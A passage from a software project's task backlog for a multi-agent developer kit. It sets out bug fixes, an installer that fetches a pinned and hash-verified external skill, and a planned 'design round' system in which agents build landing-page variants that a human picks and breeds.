- **Paths:** install.sh, kit/.uak/tests/test_cursor_skills_keep.py
- **Acceptance:** install/--update removes a skill folder from `.cursor/skills` only when its files equal a version the kit shipped (known-files.txt hashes, as the rest of --update decides); an edited copy stays, and install prints "kept .cursor/skills/NAME: edited by the team; Cursor also reads .agents/skills", why (v6.1.0 review of UAK-041): an edited kit skill in .cursor/skills was deleted because only its name was compared
- **Tests:** unedited_kit_skill_copy_is_removed, edited_kit_skill_copy_is_kept_and_named
- **Verify:** `python3 kit/.uak/tests/test_cursor_skills_keep.py`
- **Next step:** the .cursor/skills cleanup in install.sh

## UAK-048 · Cursor model IDs from Cursor's official pages

- **Type:** chore
- **Priority:** P2
- **Estimate:** 30 min
- **Depends on:** None
- **Paths:** scripts/gen_harness.py, kit/.cursor/agents/, kit/.uak/docs/ORCHESTRATION.md
- **Acceptance:** the Cursor strong and fast IDs (`claude-opus-5-5[effort=high]`, `composer-2.5`) are checked against cursor.com/docs/models and cursor.com/docs/subagents; each is replaced only by an ID those pages show; the standard (not fast) variant is chosen where the syntax allows (`composer-2.5[]` if that is the documented way); sources and date in the docstring; `gen_harness.py --check` green, why (v6.1.0 review of UAK-042): neither ID appears verbatim in Cursor's docs
- **Verify:** `python3 scripts/gen_harness.py --check`
- **Next step:** the cursor column of TIERS in scripts/gen_harness.py

## UAK-049 · A refused `wt new` leaves no unused identity

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/wt, kit/.uak/tests/test_wt_refused_identity.py
- **Acceptance:** when the claim of `wt new ID` is refused (overlap, dependency, freeze, owners), no new identity is registered on claims and no branch or worktree is left; a retry after the blocker clears picks the same free identity, why (v6.1.0 session): refused claims created joahanmorales-6, -7, -9 and -11, which never held a task
- **Tests:** refused_claim_registers_no_identity, retry_reuses_the_free_identity
- **Verify:** `python3 kit/.uak/tests/test_wt_refused_identity.py`
- **Next step:** the identity registration before the claim in kit/.uak/bin/wt

## UAK-050 · `plan --amend` checks overlaps the way claims do

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1.5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/plan.sh, kit/.uak/tests/test_plan_amend_overlap.py
- **Acceptance:** amending a task that holds no reservation (AVAILABLE) never fails on overlap: it prints "UAK-NNN's new Paths overlap UAK-MMM (CLAIMED/REVIEW): its claim will wait for it" and publishes; the claim gate still refuses the overlapping claim later, amending several tasks in one file checks each task against the others' NEW Paths (an amend that drops a file from one task frees it for another in the same file), a CLAIMED or REVIEW task whose new Paths overlap another live claim is still refused, as today, why (v6.1.0 session): the human had to run four amends in a fixed order; UAK-038 (AVAILABLE) was refused twice for tasks only waiting for review
- **Tests:** available_task_amend_overlap_warns_and_publishes, one_file_amend_uses_the_new_paths_of_the_others, claimed_task_amend_overlap_is_still_refused
- **Verify:** `python3 kit/.uak/tests/test_plan_amend_overlap.py`
- **Next step:** the overlap check of plan_amend_mutate in kit/.uak/bin/lib/plan.sh

## UAK-051 · `uak lint` warns when a task's own words point outside its Paths

- **Type:** feature
- **Priority:** P2
- **Estimate:** 1.5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/lint.sh, kit/.uak/tests/test_lint_paths_hint.py
- **Acceptance:** for each backlog task, a file path or a function name in its `Next step:` or Acceptance that the code map places in a file outside its Paths gives `LINT WARNING: UAK-NNN mentions coord_next (kit/.uak/bin/uak-coordination), outside its Paths`; plan files get the same warning before publishing (`uak plan FILE` prints it, never fails on it), no map yet → silent; at most 5 warnings per task, why (v6.1.0 session): 4 of 16 tasks needed a Paths amend because the function they changed lived in another file
- **Tests:** next_step_function_outside_paths_warns, mention_inside_paths_is_silent
- **Verify:** `python3 kit/.uak/tests/test_lint_paths_hint.py`
- **Next step:** a new lint_paths_hint next to lint_tests_named in kit/.uak/bin/lib/lint.sh

## UAK-052 · The merge gate can run only the affected tests, CI runs the rest

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-045
- **Paths:** kit/.uak/bin/smoke, kit/.uak/bin/lib/review-merge.sh, kit/.uak/docs/PROTOCOL.md, kit/.uak/tests/test_merge_affected.py
- **Acceptance:** with `Merge-Smoke: affected` in PROJECT.md, `uak merge` runs kit_lint (or the project's smoke) + the task's Verify + the test files that name a changed file or were changed themselves, instead of the whole suite; default stays `full`; the merge record says which (`Smoke: affected 7 of 52 test files`), with `affected`, a merge whose diff touches the engine's shared files (lib/core.sh, lib/tx.sh, uak-coordination) still runs the whole suite, after it merges, the human may set `Merge-Smoke: affected` in the kit repo's .uak/PROJECT.md (CI still runs every test on every push), why (v6.1.0 session): each `uak merge` ran the full suite on the maintainer's machine, over 10 minutes per task
- **Tests:** affected_mode_runs_only_matching_tests, engine_core_change_runs_everything, default_is_full
- **Verify:** `python3 kit/.uak/tests/test_merge_affected.py`
- **Next step:** the smoke call in the merge gate of kit/.uak/bin/lib/review-merge.sh

## UAK-053 · One canonical-backlog builder, and status from any clone

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak-coordination, kit/.uak/bin/lib/backlog.sh, kit/.uak/tests/test_status_planned.py
- **Acceptance:** coord_init calls backlog_canonical (lib/backlog.sh) instead of its own copy; claims_diff shows 0 differences, `uak status ID` for a task published with `uak plan` prints its Paths and Verify from a fresh clone at an older commit of main too (the reviewer saw "not in TASKS.md" from its clone four times); if it cannot, the message says which backlog it read and how to refresh, why (v6.1.0 review of UAK-034 and the reviewer's notes)
- **Tests:** status_from_an_old_clone_shows_a_planned_task
- **Verify:** `python3 kit/.uak/tests/test_status_planned.py`
- **Next step:** the builder in coord_init of kit/.uak/bin/uak-coordination
## UAK-054 · The merge gate runs the full suite in parallel shards on the local machine

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/smoke, kit/.uak/docs/PROTOCOL.md, kit/.uak/tests/test_smoke_parallel.py
- **Acceptance:** `bash .uak/bin/smoke --package-only --jobs N` (and `Smoke-Jobs: N` in PROJECT.md, read by the gate's smoke) runs the suite's test files in N balanced shards at once, the same split CI uses (`UAK_SMOKE_TESTS` per shard, balanced by the timings test_ci_shards already knows), and fails if any shard fails, printing each failing shard's tail; default 1 (today's behaviour), every shard gets its own TMPDIR and HOME-like scratch so tests cannot collide; the result is identical to a serial run on the kit's suite (same PASS/FAIL set), `--jobs auto` uses the CPU count minus one, at most 4, why (v6.1.0 and v6.1.1): every `uak merge` on the maintainer's machine ran the whole suite serially, over 10 minutes per task; `Merge-Smoke: affected` cannot help the kit itself because almost every task touches `.uak/bin/`
- **Tests:** jobs_split_runs_every_file_once, a_failing_shard_fails_the_run, default_is_serial
- **Verify:** `python3 kit/.uak/tests/test_smoke_parallel.py`
- **Next step:** the test-file loop of the package mode in kit/.uak/bin/smoke
## UAK-055 · The installer brings the MotionSites web-builder skill, pinned and verified, never vendored

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** install.sh, kit/.uak/settings/external-skills.tsv, kit/.uak/bin/doctor, kit/.uak/tests/test_external_skills.py
- **Acceptance:** `kit/.uak/settings/external-skills.tsv` lists external skills as `name<TAB>repo URL<TAB>commit SHA<TAB>subfolder<TAB>tree SHA`; its first row is `motionsites-web-builder`, https://github.com/Motionsites-AI/claude-skill.git, commit faa30d512e3973e58675c72101a7ef42ed37ae83, `plugins/motionsites-web-builder/skills/motionsites-web-builder`, tree fcab79cb38339708d406c475268172259f2765e7, install.sh (fresh install and `--update`) fetches each row with git only (`git init` + `git fetch --depth 1 origin <commit>` in a temp dir; no curl, no jq), checks `git rev-parse <commit>:<subfolder>` equals the pinned tree SHA, and copies the subfolder to `.claude/skills/<name>` and `.agents/skills/<name>`; a mismatch installs nothing and says so, no network, a refused fetch or a missing git never fails the install: one line `external skill <name> not installed: <reason>; landings use landing-story alone` and exit 0, the skill is never committed into the kit repo: its examples and media are © MotionSites and may not be redistributed as a collection (its LICENSE §2); a kit_lint-style check in the test fails if `kit/` contains a file from that skill, `uak doctor` prints `external skills: motionsites-web-builder ok (faa30d5)` or what is missing and the command that installs it (`bash .uak/bin/uak start --update` or the install line), Windows (Git Bash) and macOS (bash 3.2) paths: the temp dir comes from `mktemp -d` with a fallback, and is removed on every exit path
- **Tests:** fetch_pinned_skill_installs_both_harness_dirs, tree_mismatch_installs_nothing, offline_install_still_succeeds, kit_never_contains_external_skill_files, doctor_reports_external_skill
- **Verify:** `python3 kit/.uak/tests/test_external_skills.py`
- **Next step:** the skills loop near `for s in $skills; do putdir` in install.sh (tests use a local bare repo as the remote, never the network)

## UAK-056 · landing-story builds every landing with the MotionSites workflow, and the skills stop asking for "bigger"

- **Type:** feature
- **Priority:** P1
- **Estimate:** 1.5 h
- **Depends on:** None
- **Paths:** kit/.uak/skills/landing-story/SKILL.md, kit/.uak/skills/product-ui/SKILL.md, kit/.uak/tests/test_landing_skills.py
- **Acceptance:** landing-story keeps what it owns (the story beats from IDEA.md, numbers with sources, the real product wow) and, when `.claude/skills/motionsites-web-builder` exists, builds the page with that skill's steps 2–6: read the 2–3 closest examples, get real media (the team's own assets first, then generated, then its media shelf), write the precise spec from its template, build, then its look-and-fix loop with `scripts/shoot.py` until its rubric averages 8+ with nothing under 7, or 3 rounds, without that skill, the same order with the kit's own tools (webapp-testing screenshots), so a landing is never delivered unseen, scale bounds from the F0 catalog (docs/design/failures.md): hero display at most 96 px at 1280 and 48 px at 390, body 16–18 px, primary buttons 40–52 px tall, at most 6 palette colors besides media; "mega type" in vw only when the human picked it in a round. Why (F0, 2026-11-11): the two landings scored 1 and "giant" had 168 and 207 px display type; the one scored 5 topped out at 36 px, the line that asks for "bigger type, the brand color at full strength" (landing-story) and the self-checks "Is the hero the biggest and most colorful thing?" / "the most saturated thing on screen" (product-ui) are replaced by "Is the hero the most important thing, and does it read in 3 seconds at 1280 and 390?", the landing starts from material: the team's logo, mascot, photos, the real map or the product's own screen; if there is none, the agent asks the human for one before designing (one line) and goes on with generated or shelf media if nobody answers in 10 min, in kit runs the MotionSites promotional block and nudges are not shown (the kit's human asked; the skill's own rule allows it): one line in landing-story says so
- **Tests:** landing_story_uses_motionsites_steps_when_present, landing_story_falls_back_to_kit_screenshots, scale_bounds_are_stated, no_bigger_type_instruction_left, product_ui_hero_check_is_importance_not_size, no_promo_line_present
- **Verify:** `python3 kit/.uak/tests/test_landing_skills.py`
- **Next step:** the "## 1. Structure" and craft sections of kit/.uak/skills/landing-story/SKILL.md

## UAK-057 · `uak design round`: a landing tournament round with a design genome per variant

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/design, kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/commands.tsv, kit/.uak/tests/test_design_round.py
- **Acceptance:** `bash .uak/bin/uak design round [--screen landing] [--n N] [--seed S]` (default landing, N 8, max 20) creates `.uak/design/rounds/R<k>/` with `brief.md` (the landing's story beats pulled from IDEA.md: one line, proof number with source, wow, steps, users, ask; a missing beat is listed as missing, never invented) and `v<i>/genome.json` for each variant, a genome has 8 genes, each with a fixed list of values: type (grotesk, geometric, serif display, mono-led, rounded, condensed), scale (restrained, standard, bold; all inside the F0 bounds), color (ink + one accent, brand duo, dark media, light paper, saturated field), layout (split hero, full-bleed media, editorial column, product screen first, scroll story), components (hairline, solid blocks, glass, soft), imagery (product screenshot, video loop, 3D cut-out, illustration, type only), motion (still, entrance, scroll, pointer), voice (plain, bold claim, numbers first); plus a recipe (motionsites when installed, landing-story, frontend-design, design-taste-frontend) rotated across variants, no two variants of a round share more than 3 genes; the same seed gives the same round; values are spread so each gene's values appear before any repeats, each `v<i>/TASK.md` is the instruction an agent follows to build that variant as `v<i>/index.html` (static, one file, same brief and content in every variant, only the design changes), then capture `v<i>/1280.png` (1280×720 and full page) and `v<i>/390.png`, before writing anything it prints the cost: N variants × the per-variant token estimate from `Design-Variant-Tokens:` in PROJECT.md (default 60k) and the model tier, and asks for `--yes` (or the human runs it); `--dry-run` prints the genomes only, `uak design shoot R<k>` captures any variant whose PNGs are missing (playwright via the webapp-testing skill's helper or MotionSites `scripts/shoot.py`, whichever is installed) and lists what it could not capture
- **Tests:** round_writes_brief_and_genomes, no_two_variants_share_more_than_three_genes, same_seed_same_round, missing_beat_is_listed_not_invented, cost_is_printed_and_needs_yes, shoot_reports_missing_captures
- **Verify:** `python3 kit/.uak/tests/test_design_round.py`
- **Next step:** a new `design` row in kit/.uak/bin/lib/commands.tsv beside `design-gallery`

## UAK-058 · `uak design pick`: the human picks K of N in the browser and the picks are saved

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2.5 h
- **Depends on:** UAK-057
- **Paths:** kit/.uak/bin/design-gallery, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/tests/test_design_pick.py
- **Acceptance:** `bash .uak/bin/uak design pick R<k> [--k 3]` (or `design-gallery --round R<k>`) opens one page with every variant at 1280 and 390 (same open/serve/Tailscale/ssh -L behaviour as design-gallery today), the genome of each under it, keyboard picking (number keys or arrows + space), a one-line note per pick and an optional note per variant, saving writes `R<k>/picks.json` (`{picked: [ids in order], notes: {id: text}, by, at}`) through a tiny local server bound to 127.0.0.1 and the Tailscale address only; the page shows "Saved" only after the server answered, picking more or fewer than K is allowed with a warning; a second save replaces the first, over SSH it prints the URLs and returns, like design-gallery --serve; `--stop` ends the server, no network calls from the page (fonts and scripts inline or none)
- **Tests:** pick_page_lists_every_variant, save_writes_picks_json, wrong_count_warns_but_saves, server_binds_local_only
- **Verify:** `python3 kit/.uak/tests/test_design_pick.py`
- **Next step:** the HTML writer in kit/.uak/bin/design-gallery (cards loop) and a `--round` branch beside `--serve`

## UAK-059 · `uak design round --from R<k>`: the next round is bred from the human's picks

- **Type:** feature
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-057, UAK-058
- **Paths:** kit/.uak/bin/lib/design_breed.py, kit/.uak/tests/test_design_breed.py
- **Acceptance:** from `R<k>/picks.json`: about half the new variants are one-gene mutations of a pick, about a third are crossovers of two picks (genes taken from each), and 2 are wildcards with no pick's genes; the "max 3 shared genes" rule still holds inside the new round, every new genome.json records its parents and what changed (`"from": ["R1/v3"], "mutated": "color"`), the human's notes travel into each child's TASK.md ("keep this type", "hate the color"), the stop rule: when the human's first pick is a child of the previous first pick with the same genome for two rounds, `uak design round --from` says the direction has converged and prints the `uak design lock R<k>/v<i>` command instead of breeding
- **Tests:** children_follow_mutation_crossover_wildcard_mix, parents_recorded, notes_reach_children, converged_round_stops
- **Verify:** `python3 kit/.uak/tests/test_design_breed.py`
- **Next step:** reuse the genome lists and the shared-gene check from kit/.uak/bin/lib/design_round.py (import, do not copy)

## UAK-060 · Every sprint's design lock starts with a landing round the human picks from

- **Type:** feature
- **Priority:** P1
- **Estimate:** 1.5 h
- **Depends on:** UAK-056, UAK-057, UAK-058
- **Paths:** kit/.claude/commands/uak-design-lock.md, kit/.gemini/commands/uak-design-lock.toml, kit/.agents/skills/uak-design-lock/SKILL.md, kit/.agents/skills/uak-design-lock/agents/openai.yaml, kit/.uak/tests/test_design_lock_round.py
- **Acceptance:** `/uak-design-lock` step 2–4 become: `uak design round --screen landing --n 6` (8 when the event is 24 h or more), one agent per variant in parallel, `uak design shoot`, `uak design pick --k 2`; then one bred round of 4 from the picks; the human's final pick becomes the direction, and its genome fills DESIGN.md (type, scale, color, components, motion), events under 6 h: one round of 4, no breeding, the landing is built for real in the first hours (landing-story), not left for the last hour; the app screens copy the locked direction as today, the generated harness files come from `python3 scripts/gen_harness.py` (never edited by hand) and `gen_harness.py --check` passes
- **Tests:** design_lock_runs_a_landing_round, short_event_single_round, generated_harness_matches
- **Verify:** `python3 kit/.uak/tests/test_design_lock_round.py && python3 scripts/gen_harness.py --check`
- **Next step:** steps 2–4 of kit/.claude/commands/uak-design-lock.md

## UAK-061 · design-lint flags oversized type and controls (the F0 failure no gate caught)

- **Type:** feature
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/design-lint, kit/.uak/tests/test_design_lint_scale.py
- **Acceptance:** design-lint warns on a CSS/TSX font size above 96 px (px, rem at 16, Tailwind `text-[...]` and `text-8xl`/`text-9xl`, and the max of a `clamp()`), on vw font sizes above 12vw, and on a button/input height above 56 px; each warning names file:line and the F0 bound, a deliberate exception carries `design-lint: ok <reason>` on the line, like the existing checks, warnings, not failures, so a hackathon is never blocked by them; `--strict` makes them fail
- **Tests:** px_rem_and_tailwind_sizes_over_bound_warn, clamp_max_counts, vw_over_bound_warns, ok_comment_silences, strict_fails
- **Verify:** `python3 kit/.uak/tests/test_design_lint_scale.py`
- **Next step:** the check list in kit/.uak/bin/design-lint (after the raw palette check)
## UAK-062 · A taste profile learned from every pick, kept per human across projects

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2.5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/design_taste.py, kit/.uak/tests/test_design_taste.py
- **Acceptance:** `design_taste.update(project_root, human)` reads every round of the project (`.uak/design/rounds/R*/genome.json` + `picks.json`) and folds it into `~/.uak/taste/<human>.json` (`UAK_TASTE_HOME` overrides the folder): per gene value, how often it was shown, picked first, picked, and never picked; the human's notes per gene value; and the project's final direction (the last converged or final pick) with its genome, project name and date, the profile stores traits, not templates: weights per gene value (Laplace-smoothed picked/shown), never a palette's hex values or a whole page; the final genomes are kept only as "past directions" for novelty (UAK-063), idempotent: folding the same round twice changes nothing (each round is keyed by project + round id), `design_taste.show(human)` prints, per gene, the values from most to least liked with counts, and the past directions, in under 40 lines, a profile with fewer than 10 picks says it is still learning (`confidence: low`) so rounds keep exploring, Why (v6.2, the human): once a genome wins, every project must not come out the same; the kit learns what the human likes, not what one page looked like
- **Tests:** folds_picks_into_weights, folding_twice_is_idempotent, stores_traits_not_hex, past_directions_recorded, low_confidence_under_ten_picks
- **Verify:** `python3 kit/.uak/tests/test_design_taste.py`
- **Next step:** read genome.json / picks.json the way kit/.uak/bin/lib/design_breed.py does (import its readers, do not copy)

## UAK-063 · Round 1 of a new project is seeded by taste, shaped by the project, and never repeats a past direction

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-062
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/tests/test_design_round_taste.py
- **Acceptance:** `uak design round` (first round of a project) draws gene values weighted by the human's profile (`--human NAME`, default `UAK_HUMAN`, then git user.name): liked values are more likely, never certain; with `confidence: low` or no profile it draws as today, exploration stays: at least 2 variants per round (1 when N ≤ 4) ignore the profile entirely (wildcards), and the ≤ 3 shared genes rule still holds, novelty: no variant shares more than 5 of the 8 genes with any past direction in the profile (another project's winner), so a new project never starts as a copy of the last one; `--allow-repeat` lifts it, the project shapes the round, not only the profile: (a) the default seed comes from the project's name, not 1; (b) the color gene gets the project's own brand colors when they exist (hex values in IDEA.md §0, CSS custom properties under web/, fills in SVGs under assets/ or web/public/), written into brief.md as "Brand colors (from the project)"; (c) the imagery gene prefers what the project really has (real product screens, photos, video, a map, a mascot) — values with no material behind them are drawn less; (d) brief.md gets a "Subject world" beat: the agent building each variant lists 3–5 concrete things from the project's domain (its objects, instruments, units, local vernacular) and uses at least one as a visual element, each genome.json records why each gene was chosen (`"why": {"color": "brand duo · project colors #0367FC #0B1020", "type": "taste 0.71", "layout": "wildcard"}`) so the human can see what the kit learned, the cost line and `--dry-run` show how many variants come from taste, wildcards and novelty constraints
- **Tests:** liked_values_drawn_more_often, wildcards_ignore_taste, never_repeats_a_past_direction, seed_comes_from_project_name, project_colors_reach_the_brief, imagery_follows_available_material, why_is_recorded
- **Verify:** `python3 kit/.uak/tests/test_design_round_taste.py && python3 kit/.uak/tests/test_design_round.py`
- **Next step:** `make_genomes` in kit/.uak/bin/lib/design_round.py (add an optional weights/constraints argument; keep its signature compatible for design_breed.py)

## UAK-064 · `uak design taste`: update and show the profile; the pick saves feed it

- **Type:** feature
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-062
- **Paths:** kit/.uak/bin/design, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/tests/test_design_taste_cli.py
- **Acceptance:** `bash .uak/bin/uak design taste [--human NAME]` prints the profile (design_taste.show); `uak design taste --update` folds the current project's rounds, a save in `uak design pick` folds that round into the picker's profile right away (the name typed on the page, else UAK_HUMAN); a failure to write the profile never fails the save, it is reported on the page, `uak design taste --forget PROJECT` drops one project's rounds and direction from the profile (the human may want a fresh start), CLI.md regenerated by scripts/gen_registry.py
- **Tests:** taste_command_prints_profile, pick_save_updates_profile, forget_drops_a_project
- **Verify:** `python3 kit/.uak/tests/test_design_taste_cli.py`
- **Next step:** the `pick` branch of kit/.uak/bin/design and the save handler in kit/.uak/bin/lib/gallery_pick.py

## UAK-065 · Bred rounds read the human's notes: mutate what the note names, and never send wildcards into rejected genes

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/design_breed.py, kit/.uak/tests/test_design_breed_notes.py
- **Acceptance:** a pick's note that names a gene ("colores", "color", "fondo", "background" → color; "tipografía", "letra", "font" → type; "espacio", "acomodación", "layout", "flujo" → layout; "animación", "movimiento" → motion; "formal", "divertida", "tono" → voice; Spanish and English) makes that gene the one mutated for that parent's children; with no named gene it stays random, a variant the human did not pick and whose note is negative ("no me gustó", "la peor", "lastiman", "feo", "hate", "ugly") marks its gene values as rejected for the next round: wildcards may not use them; when the "no pick's value" rule leaves only rejected values for a gene, the wildcard takes a picked value instead (it is still a wildcard on the other genes), each child's genome.json records `"because": "note on R1/v6: el fondo debería ser completamente blanco → color"` when a note chose the gene, Why (AXIA R2, 2026-11-11): the human picked 3 and annotated all 6, but breeding mutated scale where the note asked for colors, and both wildcards fell on the saturated blue fields the human said "hurt the eyes"; the lead had to search seeds and override two genes by hand
- **Tests:** note_naming_color_mutates_color, rejected_values_never_reach_wildcards, wildcard_falls_back_to_a_picked_value, because_is_recorded
- **Verify:** `python3 kit/.uak/tests/test_design_breed_notes.py && python3 kit/.uak/tests/test_design_breed.py`
- **Next step:** the mutation and wildcard choice in kit/.uak/bin/lib/design_breed.py

## UAK-066 · design-lint checks a round's static variants (tokens inside the page's <style>)

- **Type:** bug
- **Priority:** P2
- **Estimate:** 45 min
- **Depends on:** None
- **Paths:** kit/.uak/bin/design-lint, kit/.uak/tests/test_design_lint_html.py
- **Acceptance:** tokens (CSS custom properties) inside an .html file's <style> count as design tokens, so design-lint no longer prints DESIGN_LINT_SKIP for a folder of static pages and runs its scale checks (UAK-061) and tells on them, `design-lint .uak/design/rounds/R<k>` lints every v*/index.html of a round and names the variant in each finding, Why (AXIA R1): design-lint skipped all six variants of the first real round ("no design tokens yet") because their tokens live in <style>, so its giant-type warnings never ran where they matter most
- **Tests:** html_style_tokens_count, round_folder_lints_each_variant, scale_warning_names_the_variant
- **Verify:** `python3 kit/.uak/tests/test_design_lint_html.py`
- **Next step:** the token detection at the top of kit/.uak/bin/design-lint (the `tokfiles` find)

## UAK-067 · `uak design shoot` gives videos a real poster and the human sees full pages, not only the fold

- **Type:** feature
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-063, UAK-064
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/tests/test_design_shoot_full.py
- **Acceptance:** the Playwright capture waits for media: a <video> is seeked to 30 % of its length (or to its poster) before the shot, so captures never show an empty first frame, captures also write 1280-full.png and 390-full.png; the pick page shows the fold by default and the full page on a toggle, plus a link to each variant's live index.html served by the same server, Why (AXIA R1): two variants looked broken in their captures because the video's first frame is empty; the human judged six landings from their first screen only
- **Tests:** video_is_not_captured_blank, full_page_captures_written, pick_page_links_live_variant
- **Verify:** `python3 kit/.uak/tests/test_design_shoot_full.py`
- **Next step:** the playwright branch of `capture_one` in kit/.uak/bin/lib/design_round.py
## UAK-068 · Landings fill the desktop and open with a stand-by spectacle: the `stage` gene

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2.5 h
- **Depends on:** UAK-063
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/skills/landing-story/SKILL.md, kit/.uak/tests/test_design_stage.py
- **Acceptance:** a 9th gene `stage` with values: three.js scene, three.js point cloud from the team's own image, three.js scroll-driven, canvas 2D generative, SVG/CSS animation, real video with a live overlay, still (no animation); drawn like the others (≤ 3 shared genes, taste, wildcards); `still` is drawn at most once per round, every TASK.md (and landing-story) states: design for 1440 and 1920 first, then 390; the hero is full-bleed; content containers ≥ 1200 px at 1440 (a text column may be narrower, the composition fills the screen); no section with wide empty gutters, the hero is a stand-by loop for a projector: it runs with no interaction in a 10–15 s cycle and tells the project to a stranger (subject → what the product finds → the result → the wow); reduced motion gives a complete still, images: never show a raster upscaled; recreate the subject (3D, points, line art, vector) or show it at ≤ native size; real result charts may be rebuilt as live SVG/HTML from their real numbers, three.js rules in TASK.md: pinned CDN import map (three@0.170.0), DPR ≤ 2, pause when hidden, a designed still when WebGL is missing, no branded 3D models, no fetches but the CDN and fonts, glows, neon blurs and soft gradient haze are listed as tells (the human: "AI slop"), Why (AXIA R1–R2, 2026-11-11): every variant sat in a 600–900 px column with empty sides on a desktop; the human wants landings that make a hackathon room turn their heads while the team sets up, with three.js when it fits; resized car renders and result captures "looked stretched and ugly"
- **Tests:** stage_gene_drawn_with_still_at_most_once, task_states_desktop_first_bounds, task_states_standby_loop, task_forbids_upscaled_rasters, three_rules_pinned_cdn, landing_story_has_the_same_rules
- **Verify:** `python3 kit/.uak/tests/test_design_stage.py && python3 kit/.uak/tests/test_design_round.py`
- **Next step:** GENES and task_text in kit/.uak/bin/lib/design_round.py; section 2 of landing-story

## UAK-069 · `uak design shoot` judges what the human judges: 1920 projector shot, served over http, WebGL, and a QA line

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-067, UAK-068
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/tests/test_design_shoot_qa.py
- **Acceptance:** the Playwright capture serves the round folder over a local http server (canvas pixel reads and fetches fail on file://), launches Chromium with software WebGL (`--use-angle=swiftshader --enable-unsafe-swiftshader`), and shoots 1920×1080 (`1920.png`, the projector) besides 1280 and 390, ~3 s after load so animations are mid-cycle, a QA line per viewport: WebGL available, page errors (count + first), horizontal overflow, the width of the content's bounding box as a share of the viewport (warn under 75 % at 1920 and 1440: "narrow page, empty gutters"), and every <img> drawn larger than its natural size × DPR ("upscaled raster: file, natural → drawn"), `uak design pick` shows the 1920 shot first, the QA warnings under each variant, and links to the live page, the shoot exits non-zero when any variant has page errors, and lists them, Why (AXIA R1–R3): the lead had to hand-patch the capture script for 1920, http and WebGL, and the human found the narrow pages and stretched images by eye; the kit should catch both before the human looks
- **Tests:** serves_over_http_so_canvas_reads_work, writes_1920_shot, flags_narrow_page, flags_upscaled_raster, page_errors_fail_the_shoot, pick_page_shows_qa_and_1920
- **Verify:** `python3 kit/.uak/tests/test_design_shoot_qa.py`
- **Next step:** `capture_one` in kit/.uak/bin/lib/design_round.py (the reference implementation is /home/joahan/Proyectos/design-rounds/bin/shoot.js, a Node script; port its behavior to the Python/Playwright path and keep the UAK_DESIGN_SHOOT override)
## UAK-070 · Every design round measures its tokens and its time, and the next estimate uses them

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2.5 h
- **Depends on:** UAK-069, UAK-064
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/bin/lib/design_metrics.py, kit/.uak/tests/test_design_metrics.py
- **Acceptance:** each variant records `metrics.json` in its folder: started (TASK.md written), first page (first index.html write), done (last capture), wall seconds, look-and-fix passes (captures taken), and tokens with their source: the agent's reported usage when the builder writes it (`uak design done R<k> v<i> --tokens N` — one line in TASK.md tells the agent to run it with its usage), else the kit's own token records for that session (`uak tokens`), else `null` with the reason (never 0, never estimated), `uak design report R<k>` prints one row per variant (tokens, minutes, passes, page errors) and the round's totals: tokens, wall time in parallel (longest variant), and tokens per picked variant; `--all` lists every round of the project with cumulative totals, the cost line before a round uses the measured median tokens per variant of this human's past rounds (by stage family: still/SVG/canvas vs three.js; from the taste profile store) and says where the number comes from; the 60k default only when there is no history, labeled "no history", the cost line also estimates wall time (median minutes per variant at the given parallelism) and warns when a round won't fit before the event's next deadline in `uak clock` (sprint), `uak design pick` shows each variant's tokens and minutes under its captures, and the round's totals in the header, the machine's load is recorded with each variant (1-min load average at start and end), so wall time inflated by an overloaded machine is visible, Why (AXIA R1–R3, 2026-11-11): in a hackathon, tokens and minutes decide whether a round fits. Measured by hand from the harness: R1 ≈ 454k tokens (partial, a usage limit cut it), R2 415k tokens in about 2.5 min wall (60–75k per variant), R3 812k tokens and 54 min wall (119–156k per variant: three.js spectacle, an overloaded Jetson). The kit's fixed 60k-per-variant estimate was off by 2× on R3.
- **Tests:** variant_metrics_written, tokens_null_with_reason_when_unknown, report_totals_and_parallel_wall, estimate_uses_measured_median_by_stage, deadline_warning_in_sprint, pick_page_shows_tokens_and_minutes
- **Verify:** `python3 kit/.uak/tests/test_design_metrics.py`
- **Next step:** a new kit/.uak/bin/lib/design_metrics.py (read/write metrics.json, medians), then the cost line in design_round.py
## UAK-071 · Each variant gets a real font pair, different from the rest of the round and from past directions

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-068
